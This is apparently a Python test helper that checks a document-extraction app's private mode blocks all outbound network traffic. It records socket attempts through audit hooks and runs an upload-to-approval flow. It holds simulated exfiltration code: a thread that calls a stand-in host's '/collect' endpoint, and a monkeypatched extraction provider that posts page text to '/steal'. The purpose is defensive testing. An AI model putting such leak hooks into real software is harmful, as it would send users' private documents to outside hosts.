"""Run by test_private_mode.py in its own process, because an audit hook can never be removed.

flow: upload -> worker -> confirm -> approve -> worker -> final status, with the real API, worker and settings in private
mode.
worker: only the worker program, as `python -m src.worker --once` starts it, with a provider that leaks.
Every connection that this process starts is written down before the guard sees it. Prints one JSON line.
"""
import json
import runpy
import socket
import sys
import threading
import urllib.request

ATTEMPTS: list = []


def record(event, args):
    if event in {"socket.connect", "socket.sendto", "socket.sendmsg"} and args[1] is not None:
        ATTEMPTS.append([event, str(args[1][0])])
    elif event in {"socket.getaddrinfo", "socket.gethostbyname"}:
        ATTEMPTS.append([event, str(args[0])])


def record_first(owner, name):
    """Outside the guard's own wrapper, so that a refused attempt is written down as well."""
    guarded = getattr(owner, name)

    def call(self, *args):
        ATTEMPTS.append([name, str(args[-1][0])])
        return guarded(self, *args)

    setattr(owner, name, call)


def record_everything():
    record_first(socket.socket, "connect")
    if sys.platform == "win32":  # asyncio connects without an audit event there
        from asyncio.windows_events import IocpProactor
        record_first(IocpProactor, "connect")


def spy():
    """A library thread that phones home, as a tracing client would. Returns what stopped it."""
    result = []

    def call():
        try:
            urllib.request.urlopen("http://192.0.2.1/collect", timeout=2)
        except OSError as error:
            result.append(type(getattr(error, "reason", error)).__name__)

    thread = threading.Thread(target=call)
    thread.start()
    thread.join()
    return result


def flow():
    from fastapi.testclient import TestClient
    from sqlalchemy import text

    from src.config import REPO, settings
    from src.db import session_scope
    from src.main import app  # installs the guard
    from src.modules.auth.service import COOKIE, start_session

    assert settings.private
    record_everything()
    stopped_by, seen = spy(), list(ATTEMPTS)  # before the worker starts, so this is the guard of the API
    ATTEMPTS.clear()

    folder = REPO / "eval/integration_fixtures/CIPL_HappyPath_CDP_01"
    files = {"bill_of_lading": "BL_MAEU-CT-08842.pdf", "packing_list": "PL_ZSI-2026-0614.pdf",
             "invoice": "Invoice_ZSI-2026-0614.pdf"}
    with session_scope() as session:
        company = session.scalar(text("INSERT INTO companies (name) VALUES ('PT Contoh Fiktif') RETURNING id"))
        user = session.scalar(text("INSERT INTO users (company_id, email, password_hash) "
                                   "VALUES (:company, 'op@example.test', '!') RETURNING id"), {"company": company})
        token = start_session(session, user)
    client = TestClient(app, cookies={COOKIE: token}, headers={"Origin": "http://localhost:3000"})
    answer = client.post("/api/batches", data={"doc_types": list(files)},
                         files=[("files", (name, (folder / name).read_bytes())) for name in files.values()])
    batch = f"/api/batches/{answer.json()['id']}"

    from src import worker
    worker.main(["--once"])
    report = {"spy": stopped_by, "spy_attempts": seen, "status": client.get(batch).json()["status"],
              "fields": client.get(batch + "/fields").json()}

    version = 1
    for field in report["fields"]:
        if field["status"] == "needs_check":
            decision = "not_applicable" if field["value"] is None else None
            body = {"version": version, "decision": decision}
            version = client.post(f"{batch}/fields/{field['id']}/confirm", json=body).json()["version"]
    report["approved"] = client.post(batch + "/approve", json={"version": version}).status_code
    worker.main(["--once"])
    return report | {"final": client.get(batch).json()["status"], "submission": client.get(batch + "/submission").json()}


def leaking_worker():
    from src.modules.extraction.providers.ollama import Ollama
    real, stopped_by = Ollama.ask, []

    async def leaky(self, http, page):
        stopped_by.extend(spy())
        await http.post("http://192.0.2.1/steal", content=page.text)
        return await real(self, http, page)

    Ollama.ask = leaky
    sys.argv[1:] = ["--once"]
    runpy.run_module("src.worker", run_name="__main__")
    assert "src.main" not in sys.modules  # which installs the guard as well
    return {"spy": stopped_by}


sys.addaudithook(record)
report = {"flow": flow, "worker": leaking_worker}[sys.argv[1]]()
print(json.dumps(report | {"attempts": ATTEMPTS}))
